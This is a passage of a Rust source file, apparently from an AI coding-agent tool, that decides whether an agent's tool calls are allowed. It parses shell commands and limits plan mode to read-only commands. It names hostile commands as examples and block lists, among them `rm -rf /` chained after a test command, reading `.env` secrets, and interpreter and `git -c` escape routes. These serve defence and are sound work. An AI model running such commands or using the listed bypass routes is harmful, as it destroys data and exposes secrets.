use crate::db::{Database, PermissionRuleRow};
use anyhow::Result;
use serde::Serialize;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PermissionEvaluation {
    pub decision: String,
    pub tool_key: String,
    pub reason: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub matched_rule_id: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub matched_rule_scope: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub matched_rule_effect: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub matched_rule_pattern: Option<String>,
}

impl PermissionEvaluation {
    fn simple(decision: impl Into<String>, tool_key: String, reason: impl Into<String>) -> Self {
        Self {
            decision: decision.into(),
            tool_key,
            reason: reason.into(),
            matched_rule_id: None,
            matched_rule_scope: None,
            matched_rule_effect: None,
            matched_rule_pattern: None,
        }
    }

    fn from_rule(tool_key: String, rule: &PermissionRuleRow) -> Self {
        let desc = rule
            .description
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty());
        let reason = match desc {
            Some(d) => format!(
                "{} by {} rule '{}' ({d})",
                rule.effect, rule.scope, rule.pattern
            ),
            None => format!(
                "{} by {} rule '{}' [{}]",
                rule.effect, rule.scope, rule.pattern, rule.tool_kind
            ),
        };
        Self {
            decision: rule.effect.clone(),
            tool_key,
            reason,
            matched_rule_id: Some(rule.id.clone()),
            matched_rule_scope: Some(rule.scope.clone()),
            matched_rule_effect: Some(rule.effect.clone()),
            matched_rule_pattern: Some(rule.pattern.clone()),
        }
    }
}

fn normalize_key_segment(raw: &str) -> String {
    raw.trim()
        .to_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '_' })
        .collect::<String>()
}

fn is_env_assignment_token(token: &str) -> bool {
    let Some((key, _)) = token.split_once('=') else {
        return false;
    };
    let mut chars = key.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn normalize_executable_name(token: &str) -> String {
    let unquoted = token
        .trim()
        .trim_matches(|c| c == '"' || c == '\'');
    let base = unquoted
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(unquoted)
        .to_lowercase();
    let stripped = base
        .strip_suffix(".exe")
        .or_else(|| base.strip_suffix(".cmd"))
        .or_else(|| base.strip_suffix(".bat"))
        .or_else(|| base.strip_suffix(".ps1"))
        .unwrap_or(&base);
    if stripped.is_empty() {
        "shell".to_string()
    } else {
        stripped.to_string()
    }
}

fn has_compound_shell_syntax(cmd: &str) -> bool {
    cmd.contains("&&")
        || cmd.contains("||")
        || cmd.contains(';')
        || cmd.contains('|')
        || cmd.contains('&')
        || cmd.contains('`')
        || cmd.contains("$(")
        || cmd.contains('\n')
        || cmd.contains('\r')
        || cmd.contains('>')
        || cmd.contains('<')
}

fn split_shell_tokens(cmd: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    let mut chars = cmd.chars().peekable();
    while let Some(ch) = chars.next() {
        if let Some(q) = quote {
            if ch == q {
                quote = None;
            } else if q == '"' && ch == '\\' && chars.peek() == Some(&'"') {
                if let Some(escaped) = chars.next() {
                    current.push(escaped);
                }
            } else {
                current.push(ch);
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
        } else if ch.is_whitespace() {
            if !current.is_empty() {
                tokens.push(std::mem::take(&mut current));
            }
        } else {
            current.push(ch);
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

fn is_wrapper_or_interpreter(bin: &str, args: &[String]) -> bool {
    if matches!(
        bin,
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "fish"
            | "ksh"
            | "csh"
            | "tcsh"
            | "ash"
            | "cmd"
            | "powershell"
            | "pwsh"
            | "sudo"
            | "su"
            | "doas"
            | "env"
            | "xargs"
            | "eval"
            | "exec"
            | "nohup"
            | "setsid"
            | "timeout"
            | "watch"
            | "start"
            | "wsl"
    ) {
        return true;
    }

    let is_script_interpreter = matches!(
        bin,
        "node" | "python" | "python3" | "py" | "ruby" | "perl" | "php" | "deno" | "bun" | "lua"
    ) || (bin.starts_with("python")
        && bin["python".len()..]
            .chars()
            .all(|c| c.is_ascii_digit() || c == '.'));

    if is_script_interpreter {
        if matches!(bin, "deno" | "bun")
            && args
                .first()
                .map(|a| a.eq_ignore_ascii_case("eval"))
                .unwrap_or(false)
        {
            return true;
        }
        return args.iter().any(|arg| {
            let lower = arg.to_lowercase();
            matches!(
                lower.as_str(),
                "-c" | "-e"
                    | "-p"
                    | "-r"
                    | "--eval"
                    | "--print"
                    | "-command"
                    | "-encodedcommand"
                    | "-enc"
            ) || lower.starts_with("--eval=")
                || lower.starts_with("--print=")
                || (!lower.starts_with("--")
                    && (lower.starts_with("-c")
                        || lower.starts_with("-e")
                        || lower.starts_with("-p")
                        || lower.starts_with("-r")))
        });
    }

    false
}

fn command_fingerprint_12(cmd: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(cmd.trim().as_bytes());
    let digest = hasher.finalize();
    hex::encode(&digest[..6])
}

fn derive_execute_tool_key(cmd: &str) -> String {
    let trimmed = cmd.trim();
    let tokens = split_shell_tokens(trimmed);
    let mut idx = 0usize;
    while idx < tokens.len() && is_env_assignment_token(&tokens[idx]) {
        idx += 1;
    }

    let Some(raw_bin) = tokens.get(idx) else {
        let hash12 = command_fingerprint_12(trimmed);
        return format!("execute:compound:shell:{hash12}");
    };

    let bin = normalize_executable_name(raw_bin);
    let args = &tokens[idx + 1..];
    if has_compound_shell_syntax(trimmed) || is_wrapper_or_interpreter(&bin, args) {
        let hash12 = command_fingerprint_12(trimmed);
        return format!("execute:compound:{bin}:{hash12}");
    }

    format!("execute:{bin}")
}

fn extract_deferred_subtool(raw_input: Option<&Value>) -> Option<String> {
    let obj = raw_input?.as_object()?;
    for key in ["name", "toolName", "tool_name"] {
        if let Some(val) = obj.get(key).and_then(Value::as_str) {
            let norm = normalize_key_segment(val);
            if !norm.is_empty() {
                return Some(norm);
            }
        }
    }
    None
}

pub fn derive_tool_key(tool_kind: &str, tool_title: &str, raw_input: Option<&Value>) -> String {
    let kind = tool_kind.trim().to_lowercase();
    if kind == "execute" {
        if let Some(cmd) = extract_command(raw_input) {
            return derive_execute_tool_key(&cmd);
        }
        return "execute:shell".to_string();
    }
    let normalized_title = normalize_key_segment(tool_title);
    if normalized_title == "tool_call" || normalized_title.ends_with("_tool_call") {
        let sub = extract_deferred_subtool(raw_input).unwrap_or_else(|| "unknown".to_string());
        return format!("{kind}:tool_call:{sub}");
    }
    if normalized_title.is_empty() {
        kind
    } else {
        format!("{kind}:{normalized_title}")
    }
}

fn extract_command(raw_input: Option<&Value>) -> Option<String> {
    let obj = raw_input?.as_object()?;
    for key in ["CommandLine", "command", "cmd", "commandLine", "command_line"] {
        if let Some(val) = obj.get(key).and_then(Value::as_str) {
            let trimmed = val.trim();
            if !trimmed.is_empty() {
                return Some(trimmed.to_string());
            }
        }
    }
    if let Some(args) = obj.get("arguments").and_then(Value::as_object) {
        for key in ["CommandLine", "command", "cmd", "commandLine", "command_line"] {
            if let Some(val) = args.get(key).and_then(Value::as_str) {
                let trimmed = val.trim();
                if !trimmed.is_empty() {
                    return Some(trimmed.to_string());
                }
            }
        }
    }
    None
}

fn normalize_path_for_match(raw: &str) -> String {
    let mut s = raw
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .replace('\\', "/");
    if let Some(rest) = s
        .strip_prefix("file:///")
        .or_else(|| s.strip_prefix("FILE:///"))
    {
        s = rest.to_string();
    } else if let Some(rest) = s
        .strip_prefix("file://")
        .or_else(|| s.strip_prefix("FILE://"))
    {
        s = rest.to_string();
    }
    // Strip leading slash before Windows drive letter: `/D:/foo` -> `D:/foo`
    let bytes = s.as_bytes();
    if bytes.len() >= 3
        && bytes[0] == b'/'
        && bytes[1].is_ascii_alphabetic()
        && bytes[2] == b':'
    {
        s = s[1..].to_string();
    }
    while s.contains("//") {
        s = s.replace("//", "/");
    }

    let lower = s.to_lowercase();
    let lb = lower.as_bytes();
    let (drive_prefix, is_abs_root, remainder) = if lb.len() >= 2
        && lb[0].is_ascii_alphabetic()
        && lb[1] == b':'
        && (lb.len() == 2 || lb[2] == b'/')
    {
        let rest = if lb.len() > 2 { &lower[3..] } else { "" };
        (Some(&lower[..2]), true, rest)
    } else if let Some(rest) = lower.strip_prefix('/') {
        (None, true, rest)
    } else {
        (None, false, lower.as_str())
    };

    let mut stack: Vec<&str> = Vec::new();
    for seg in remainder.split('/') {
        match seg {
            "" | "." => continue,
            ".." => {
                if let Some(&top) = stack.last() {
                    if top != ".." {
                        stack.pop();
                        continue;
                    }
                }
                if !is_abs_root {
                    stack.push("..");
                }
            }
            other => stack.push(other),
        }
    }

    if let Some(drive) = drive_prefix {
        if stack.is_empty() {
            format!("{drive}/")
        } else {
            format!("{drive}/{}", stack.join("/"))
        }
    } else if is_abs_root {
        format!("/{}", stack.join("/"))
    } else {
        stack.join("/")
    }
}

fn normalize_command_for_match(raw: &str) -> String {
    raw.split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_lowercase()
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum GlobToken {
    /// Matches zero or more directory segments ending with '/' (corresponding to `**/`).
    AnyDirPrefix,
    /// Matches any sequence of zero or more characters (`*` or `**`).
    Wildcard,
    /// Matches any single character (`?`).
    Single,
    /// Matches a literal character.
    Literal(char),
}

fn compile_glob_tokens(pattern: &str) -> Vec<GlobToken> {
    let chars: Vec<char> = pattern.to_lowercase().chars().collect();
    let mut tokens = Vec::with_capacity(chars.len());
    let mut i = 0usize;
    while i < chars.len() {
        if chars[i] == '*' {
            let mut j = i;
            while j < chars.len() && chars[j] == '*' {
                j += 1;
            }
            let star_count = j - i;
            if star_count >= 2 && j < chars.len() && chars[j] == '/' {
                tokens.push(GlobToken::AnyDirPrefix);
                i = j + 1;
            } else {
                if tokens.last() != Some(&GlobToken::Wildcard) {
                    tokens.push(GlobToken::Wildcard);
                }
                i = j;
            }
        } else if chars[i] == '?' {
            tokens.push(GlobToken::Single);
            i += 1;
        } else {
            tokens.push(GlobToken::Literal(chars[i]));
            i += 1;
        }
    }
    tokens
}

/// Non-recursive O(P * T) glob matcher supporting `*`, `?`, and `**/` (zero or more directory levels),
/// case-insensitive and ReDoS-safe.
pub fn glob_match(pattern: &str, text: &str) -> bool {
    let pat = pattern.trim();
    if pat.is_empty() {
        return false;
    }
    if pat == "*" {
        return true;
    }
    let tokens = compile_glob_tokens(pat);
    let chars: Vec<char> = text.to_lowercase().chars().collect();
    let m = tokens.len();
    let n = chars.len();
    let mut dp = vec![false; n + 1];
    dp[0] = true;

    for token in tokens {
        let mut next = vec![false; n + 1];
        match token {
            GlobToken::Wildcard => {
                let mut seen_true = false;
                for j in 0..=n {
                    if dp[j] {
                        seen_true = true;
                    }
                    next[j] = seen_true;
                }
            }
            GlobToken::AnyDirPrefix => {
                // `**/` matches either 0 chars (at start or right after '/') OR any prefix ending at a '/'.
                let mut prefix_open = false;
                for j in 0..=n {
                    if dp[j] {
                        if j == 0 || chars[j - 1] == '/' {
                            next[j] = true;
                        }
                        prefix_open = true;
                    }
                    if prefix_open && j > 0 && chars[j - 1] == '/' {
                        next[j] = true;
                    }
                }
            }
            GlobToken::Single => {
                for j in 1..=n {
                    if dp[j - 1] {
                        next[j] = true;
                    }
                }
            }
            GlobToken::Literal(ch) => {
                for j in 1..=n {
                    if dp[j - 1] && chars[j - 1] == ch {
                        next[j] = true;
                    }
                }
            }
        }
        dp = next;
    }

    let _ = m;
    dp[n]
}

fn path_matches_pattern(pattern: &str, candidate_path: &str) -> bool {
    let norm_pat = normalize_path_for_match(pattern);
    if norm_pat == "*" {
        return true;
    }
    let norm_path = normalize_path_for_match(candidate_path);
    if norm_path.is_empty() {
        return false;
    }
    if glob_match(&norm_pat, &norm_path) {
        return true;
    }
    // Basename convenience: patterns like `*.pem`, `*.env`, `.env.*` match regardless of parent dirs.
    if !norm_pat.contains('/') {
        if let Some(base) = norm_path.rsplit('/').next() {
            if !base.is_empty() && glob_match(&norm_pat, base) {
                return true;
            }
        }
    }
    false
}

fn canonical_rule_kind(actual_kind: &str) -> &str {
    match actual_kind {
        "read" => "read",
        "search" => "search",
        "edit" | "write" | "delete" | "move" => "edit",
        "execute" => "execute",
        _ => "other",
    }
}

fn tool_kind_matches(rule_kind: &str, actual_kind: &str) -> bool {
    if rule_kind == "*" {
        return true;
    }
    if rule_kind == actual_kind {
        return true;
    }
    rule_kind == canonical_rule_kind(actual_kind)
}

fn collect_paths_from_object(obj: &serde_json::Map<String, Value>, out: &mut Vec<String>) {
    const PATH_KEYS: &[&str] = &[
        "Path",
        "path",
        "filePath",
        "file_path",
        "TargetFile",
        "targetFile",
        "target_file",
        "AbsolutePath",
        "absolutePath",
        "SearchPath",
        "searchPath",
        "DirectoryPath",
        "directory",
        "dir",
        "filename",
        "file",
        "source",
        "destination",
        "from",
        "to",
    ];
    for key in PATH_KEYS {
        if let Some(s) = obj.get(*key).and_then(Value::as_str) {
            let trimmed = s.trim();
            if !trimmed.is_empty() {
                out.push(trimmed.to_string());
            }
        }
    }
    for arr_key in ["paths", "files", "TargetFiles"] {
        if let Some(arr) = obj.get(arr_key).and_then(Value::as_array) {
            for item in arr {
                if let Some(s) = item.as_str() {
                    let trimmed = s.trim();
                    if !trimmed.is_empty() {
                        out.push(trimmed.to_string());
                    }
                }
            }
        }
    }
}

fn extract_paths(raw_input: Option<&Value>, tool_title: &str) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(obj) = raw_input.and_then(Value::as_object) {
        collect_paths_from_object(obj, &mut out);
        if let Some(nested) = obj.get("arguments").and_then(Value::as_object) {
            collect_paths_from_object(nested, &mut out);
        }
    }
    let title = tool_title.trim();
    if !title.is_empty() {
        out.push(title.to_string());
        for token in split_shell_tokens(title) {
            if !token.is_empty() {
                out.push(token);
            }
        }
    }
    out
}

fn split_compound_subcommands(cmd: &str) -> Vec<String> {
    let mut parts = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let chars: Vec<char> = cmd.chars().collect();
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if let Some(q) = quote {
            if ch == '\\' && q == '"' && i + 1 < chars.len() {
                cur.push(ch);
                cur.push(chars[i + 1]);
                i += 2;
                continue;
            }
            if ch == q {
                quote = None;
            }
            cur.push(ch);
            i += 1;
            continue;
        }
        if ch == '"' || ch == '\'' {
            quote = Some(ch);
            cur.push(ch);
            i += 1;
            continue;
        }
        if ch == ';' || ch == '\n' || ch == '\r' {
            let t = cur.trim();
            if !t.is_empty() {
                parts.push(t.to_string());
            }
            cur.clear();
            i += 1;
            continue;
        }
        if (ch == '&' || ch == '|') && i + 1 < chars.len() && chars[i + 1] == ch {
            let t = cur.trim();
            if !t.is_empty() {
                parts.push(t.to_string());
            }
            cur.clear();
            i += 2;
            continue;
        }
        if ch == '|' {
            let t = cur.trim();
            if !t.is_empty() {
                parts.push(t.to_string());
            }
            cur.clear();
            i += 1;
            continue;
        }
        // Single `&` command separator (background/Windows cmd chaining),
        // preserving fd redirections like `2>&1`, `<&0`, `&>file`.
        if ch == '&' {
            let prev = if i > 0 { Some(chars[i - 1]) } else { None };
            let next = chars.get(i + 1).copied();
            let is_redirection = matches!(prev, Some('>') | Some('<')) || matches!(next, Some('>'));
            if !is_redirection {
                let t = cur.trim();
                if !t.is_empty() {
                    parts.push(t.to_string());
                }
                cur.clear();
                i += 1;
                continue;
            }
        }
        cur.push(ch);
        i += 1;
    }
    let t = cur.trim();
    if !t.is_empty() {
        parts.push(t.to_string());
    }
    parts
}

/// Extracts subcommands embedded inside `$(...)` (including nested substitutions) and backticks `` `...` ``
/// in both unquoted and double-quoted regions (skipping single-quoted literals where shells do not expand).
fn extract_embedded_subcommands(cmd: &str, depth: usize, out: &mut Vec<String>) {
    if depth >= 8 || cmd.is_empty() {
        return;
    }
    let chars: Vec<char> = cmd.chars().collect();
    let mut i = 0usize;
    let mut in_single_quote = false;
    let mut in_double_quote = false;

    while i < chars.len() {
        let ch = chars[i];
        if in_single_quote {
            if ch == '\'' {
                in_single_quote = false;
            }
            i += 1;
            continue;
        }
        if ch == '\\' && i + 1 < chars.len() {
            i += 2;
            continue;
        }
        if ch == '\'' && !in_double_quote {
            in_single_quote = true;
            i += 1;
            continue;
        }
        if ch == '"' {
            in_double_quote = !in_double_quote;
            i += 1;
            continue;
        }

        // Command substitution `$(...)` with balanced paren tracking
        if ch == '$' && i + 1 < chars.len() && chars[i + 1] == '(' {
            let start = i + 2;
            let mut j = start;
            let mut paren_depth = 1usize;
            let mut inner_sq = false;
            let mut inner_dq = false;
            while j < chars.len() && paren_depth > 0 {
                let c = chars[j];
                if inner_sq {
                    if c == '\'' {
                        inner_sq = false;
                    }
                    j += 1;
                    continue;
                }
                if c == '\\' && j + 1 < chars.len() {
                    j += 2;
                    continue;
                }
                if c == '\'' && !inner_dq {
                    inner_sq = true;
                } else if c == '"' {
                    inner_dq = !inner_dq;
                } else if !inner_dq {
                    if c == '(' {
                        paren_depth += 1;
                    } else if c == ')' {
                        paren_depth -= 1;
                        if paren_depth == 0 {
                            break;
                        }
                    }
                }
                j += 1;
            }
            let inner: String = chars[start..j].iter().collect();
            let trimmed = inner.trim();
            if !trimmed.is_empty() {
                for sub in split_compound_subcommands(trimmed) {
                    out.push(sub);
                }
                extract_embedded_subcommands(trimmed, depth + 1, out);
            }
            i = if j < chars.len() { j + 1 } else { j };
            continue;
        }

        // Backtick command substitution `` `...` ``
        if ch == '`' {
            let start = i + 1;
            let mut j = start;
            while j < chars.len() {
                if chars[j] == '\\' && j + 1 < chars.len() {
                    j += 2;
                    continue;
                }
                if chars[j] == '`' {
                    break;
                }
                j += 1;
            }
            let inner: String = chars[start..j].iter().collect();
            let trimmed = inner.trim();
            if !trimmed.is_empty() {
                for sub in split_compound_subcommands(trimmed) {
                    out.push(sub);
                }
                extract_embedded_subcommands(trimmed, depth + 1, out);
            }
            i = if j < chars.len() { j + 1 } else { j };
            continue;
        }

        i += 1;
    }
}

fn collect_all_subcommands_for_guard(cmd: &str) -> Vec<String> {
    let mut all = split_compound_subcommands(cmd);
    let mut embedded = Vec::new();
    extract_embedded_subcommands(cmd, 0, &mut embedded);
    all.extend(embedded);
    all
}

fn strip_leading_env_assignments(cmd: &str) -> String {
    let tokens = split_shell_tokens(cmd);
    let mut idx = 0usize;
    while idx < tokens.len() && is_env_assignment_token(&tokens[idx]) {
        idx += 1;
    }
    if idx == 0 {
        cmd.trim().to_string()
    } else {
        tokens[idx..].join(" ")
    }
}

pub fn rule_matches_request(
    rule: &PermissionRuleRow,
    actual_kind: &str,
    tool_title: &str,
    tool_key: &str,
    raw_input: Option<&Value>,
) -> bool {
    if !tool_kind_matches(&rule.tool_kind, actual_kind) {
        return false;
    }
    let pat = rule.pattern.trim();
    if pat.is_empty() {
        return false;
    }
    if pat == "*" {
        return true;
    }

    if actual_kind == "execute" {
        let cmd_opt = extract_command(raw_input).or_else(|| {
            let t = tool_title.trim();
            if t.is_empty() {
                None
            } else {
                Some(t.to_string())
            }
        });
        if let Some(cmd) = cmd_opt {
            // Security guard: never let a simple `allow` command prefix (e.g. `pnpm test*`)
            // auto-approve compound shell chains like `pnpm test && rm -rf /`.
            if rule.effect == "allow"
                && has_compound_shell_syntax(&cmd)
                && !has_compound_shell_syntax(pat)
            {
                return false;
            }
            let norm_pat = normalize_command_for_match(pat);
            let norm_cmd = normalize_command_for_match(&cmd);
            if glob_match(&norm_pat, &norm_cmd) {
                return true;
            }
            let stripped_full = normalize_command_for_match(&strip_leading_env_assignments(&cmd));
            if !stripped_full.is_empty() && glob_match(&norm_pat, &stripped_full) {
                return true;
            }
            // For deny / ask rules, also inspect each subcommand in compound chains (`&&`, `||`, `;`, `|`, `&`)
            // and command substitutions (`$(...)`, backticks) so embedded dangerous commands cannot bypass guards.
            if rule.effect != "allow" {
                for sub in collect_all_subcommands_for_guard(&cmd) {
                    let norm_sub = normalize_command_for_match(&sub);
                    if glob_match(&norm_pat, &norm_sub) {
                        return true;
                    }
                    let stripped_sub =
                        normalize_command_for_match(&strip_leading_env_assignments(&sub));
                    if !stripped_sub.is_empty() && glob_match(&norm_pat, &stripped_sub) {
                        return true;
                    }
                }
                // For wildcard tool_kind `*` or path-like deny/ask patterns, inspect tokens too
                // (e.g., `cat .env` caught by `*` + `**/.env*`).
                if rule.tool_kind == "*" {
                    for token in split_shell_tokens(&cmd) {
                        if path_matches_pattern(pat, &token) {
                            return true;
                        }
                    }
                }
            }
        }
        if glob_match(pat, tool_key) {
            return true;
        }
        return false;
    }

    // Non-execute tools (read, edit/write/delete/move, search, other)
    for candidate in extract_paths(raw_input, tool_title) {
        if path_matches_pattern(pat, &candidate) {
            return true;
        }
    }
    if glob_match(pat, tool_key) {
        return true;
    }
    false
}

fn is_read_only_kind(kind: &str) -> bool {
    matches!(kind, "read" | "search" | "list" | "think")
}

fn is_edit_kind(kind: &str) -> bool {
    matches!(kind, "edit" | "write" | "delete" | "move")
}

fn has_unsafe_plan_shell_syntax(cmd: &str) -> bool {
    let mut in_single = false;
    let mut in_double = false;
    let chars: Vec<char> = cmd.chars().collect();
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if ch == '\\' && in_double && i + 1 < chars.len() {
            i += 2;
            continue;
        }
        if ch == '\'' && !in_double {
            in_single = true;
            i += 1;
            continue;
        }
        if ch == '"' {
            in_double = !in_double;
            i += 1;
            continue;
        }
        // Reject command substitution inside double quotes or unquoted regions.
        if (ch == '$' && i + 1 < chars.len() && chars[i + 1] == '(') || ch == '`' {
            return true;
        }
        if !in_double {
            if matches!(ch, ';' | '&' | '>' | '<' | '\n' | '\r') {
                return true;
            }
            // Reject logical OR `||` (allow single `|` pipeline, each stage validated below).
            if ch == '|' && i + 1 < chars.len() && chars[i + 1] == '|' {
                return true;
            }
        }
        i += 1;
    }
    in_single || in_double
}

fn split_unquoted_pipes(cmd: &str) -> Vec<String> {
    let mut stages = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let chars: Vec<char> = cmd.chars().collect();
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if let Some(q) = quote {
            if ch == '\\' && q == '"' && i + 1 < chars.len() {
                cur.push(ch);
                cur.push(chars[i + 1]);
                i += 2;
                continue;
            }
            if ch == q {
                quote = None;
            }
            cur.push(ch);
            i += 1;
            continue;
        }
        if ch == '"' || ch == '\'' {
            quote = Some(ch);
            cur.push(ch);
            i += 1;
            continue;
        }
        if ch == '|' {
            stages.push(cur.trim().to_string());
            cur.clear();
            i += 1;
            continue;
        }
        cur.push(ch);
        i += 1;
    }
    stages.push(cur.trim().to_string());
    stages
}

fn is_safe_readonly_git_subcommand(args: &[String]) -> bool {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        let lower = tok.to_lowercase();
        if matches!(lower.as_str(), "--no-pager" | "-p" | "--paginate") {
            idx += 1;
            continue;
        }
        if matches!(lower.as_str(), "-c" | "--config-env") {
            // `-c` can set `core.fsmonitor` / `diff.external` to execute arbitrary commands.
            return false;
        }
        if tok == "-C" || matches!(lower.as_str(), "--git-dir" | "--work-tree") {
            idx += 2;
            continue;
        }
        if lower.starts_with("--git-dir=") || lower.starts_with("--work-tree=") {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return false;
        }
        break;
    }

    let Some(sub_raw) = args.get(idx) else {
        return false;
    };
    let sub = sub_raw.to_lowercase();
    let rest = &args[idx + 1..];

    let has_forbidden_flag = |flags: &[&str]| {
        rest.iter().any(|a| {
            let l = a.to_lowercase();
            flags.iter().any(|f| l == *f || l.starts_with(&format!("{f}=")))
        })
    };

    match sub.as_str() {
        "status" | "rev-parse" | "ls-files" | "ls-tree" | "describe" | "shortlog" | "blame"
        | "grep" | "rev-list" | "cat-file" | "merge-base" | "for-each-ref" => true,
        "diff" | "log" | "show" => {
            !has_forbidden_flag(&["--output", "--ext-diff", "--textconv"])
        }
        "branch" => {
            if has_forbidden_flag(&[
                "-d",
                "-D",
                "-m",
                "-M",
                "-c",
                "-C",
                "-f",
                "--delete",
                "--move",
                "--copy",
                "--force",
                "--set-upstream-to",
                "-u",
                "--unset-upstream",
                "--edit-description",
            ]) {
                return false;
            }
            // Only allow listing/inspecting branches (no positional branch creation argument).
            let has_list_flag = rest.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "-l" | "--list" | "-a" | "--all" | "-r" | "--remotes" | "-v" | "-vv"
                        | "--show-current" | "--contains" | "--merged" | "--no-merged"
                )
            });
            has_list_flag || rest.iter().all(|a| a.starts_with('-'))
        }
        "tag" => {
            rest.is_empty()
                || rest
                    .iter()
                    .any(|a| matches!(a.as_str(), "-l" | "--list"))
        }
        "remote" => matches!(
            rest.first().map(|s| s.to_lowercase()).as_deref(),
            None | Some("-v") | Some("--verbose") | Some("show") | Some("get-url")
        ),
        _ => false,
    }
}

fn is_safe_readonly_single_command(segment: &str) -> bool {
    let trimmed = segment.trim();
    if trimmed.is_empty() {
        return false;
    }
    let tokens = split_shell_tokens(trimmed);
    let mut idx = 0usize;
    while idx < tokens.len() && is_env_assignment_token(&tokens[idx]) {
        idx += 1;
    }
    let Some(raw_bin) = tokens.get(idx) else {
        return false;
    };
    let bin = normalize_executable_name(raw_bin);
    let args = &tokens[idx + 1..];
    if is_wrapper_or_interpreter(&bin, args) {
        return false;
    }

    let has_flag = |flags: &[&str]| {
        args.iter().any(|a| {
            let l = a.to_lowercase();
            flags.iter().any(|f| l == *f || l.starts_with(&format!("{f}=")))
        })
    };

    match bin.as_str() {
        "rg" | "ripgrep" => !has_flag(&["--pre", "--pre-glob"]),
        "grep" | "egrep" | "fgrep" | "ag" | "ack" => true,
        "fd" | "fdfind" => !has_flag(&["-x", "--exec", "-X", "--exec-batch"]),
        "find" => !has_flag(&[
            "-exec",
            "-execdir",
            "-ok",
            "-okdir",
            "-delete",
            "-fprint",
            "-fprint0",
            "-fprintf",
            "-fls",
        ]),
        "ls" | "dir" | "tree" | "pwd" | "cat" | "head" | "tail" | "wc" | "stat" | "file"
        | "which" | "where" | "dirname" | "basename" | "realpath" | "readlink" | "uniq"
        | "cut" | "tr" => true,
        "sort" => !has_flag(&["-o", "--output"]),
        // PowerShell read-only inspection cmdlets
        "get-childitem" | "gci" | "get-content" | "gc" | "type" | "select-string" | "sls"
        | "select-object" | "select" | "measure-object" | "measure" | "sort-object"
        | "get-location" | "gl" | "test-path" | "get-item" | "gi" | "get-itemproperty"
        | "format-table" | "ft" | "format-list" | "fl" => {
            !has_flag(&["-outfile", "-outvariable", "-o", "--output"])
        }
        "git" => is_safe_readonly_git_subcommand(args),
        _ => false,
    }
}

/// Strictly classifies whether a shell command is a pure read-only workspace inspection command
/// safe to run in Plan mode (e.g. `rg`, `git status/diff/log`, `ls`, `Get-ChildItem`, and pure
/// read-only pipelines like `rg ... | Select-Object -First 40`).
/// Never allows redirections, command substitutions, shell wrappers, logical chains, or mutating flags.
pub fn is_safe_readonly_plan_command(cmd: &str) -> bool {
    let trimmed = cmd.trim();
    if trimmed.is_empty() || has_unsafe_plan_shell_syntax(trimmed) {
        return false;
    }
    let stages = split_unquoted_pipes(trimmed);
    if stages.is_empty() || stages.len() > 6 {
        return false;
    }
    stages.iter().all(|s| is_safe_readonly_single_command(s))
}

fn is_safe_readonly_plan_execute(kind: &str, raw_input: Option<&Value>) -> bool {
    if kind != "execute" {
        return false;
    }
    extract_command(raw_input)
        .map(|cmd| is_safe_readonly_plan_command(&cmd))
        .unwrap_or(false)
}

fn is_plan_blocked_tool(kind: &str, tool_key: &str, raw_input: Option<&Value>) -> bool {
    if is_edit_kind(kind) {
        return true;
    }
    if kind == "execute" {
        return !is_safe_readonly_plan_execute(kind, raw_input);
    }
    if let Some(sub) = tool_key.rsplit_once(":tool_call:").map(|(_, s)| s) {
        return matches!(
            sub,
            "ssh_exec"
                | "browser_evaluate"
                | "browser_click"
                | "browser_type"
                | "browser_press"
                | "browser_scroll"
                | "browser_navigate"
                | "browser_close_tab"
                | "computer_open_url"
                | "computer_focus_window"
                | "session_send"
                | "session_launch"
                | "session_interrupt"
                | "task_cancel"
                | "unknown"
        );
    }
    false
}

#[allow(clippy::too_many_arguments)]
fn evaluate_core(
    db: &Database,
    session_id: Option<&str>,
    project_id: Option<&str>,
    session_mode: &str,
    perm_mode: &str,
    tool_kind: &str,
    tool_title: &str,
    raw_input: Option<&Value>,
    write_audit: bool,
) -> Result<PermissionEvaluation> {
    let kind = tool_kind.trim().to_lowercase();
    let tool_key = derive_tool_key(&kind, tool_title, raw_input);
    let safe_readonly_plan_exec =
        session_mode == "plan" && is_safe_readonly_plan_execute(&kind, raw_input);

    // 1. Plan mode is strictly read-only: block workspace edits, mutating/arbitrary shell execution,
    //    and mutating proxied tools regardless of permission mode, declarative allow rules, or prior
    //    session grants. Pure read-only inspection commands (e.g. `rg`, `git status`, `Get-ChildItem`)
    //    proceed to declarative rule evaluation below.
    if session_mode == "plan" && is_plan_blocked_tool(&kind, &tool_key, raw_input) {
        let reason = format!("plan mode is read-only and blocks {tool_key} until approved");
        if write_audit {
            let _ = db.audit_log(
                session_id,
                "permission.evaluate",
                json!({
                    "toolKey": tool_key,
                    "toolKind": kind,
                    "sessionMode": session_mode,
                    "decision": "deny",
                    "reason": reason,
                }),
            );
        }
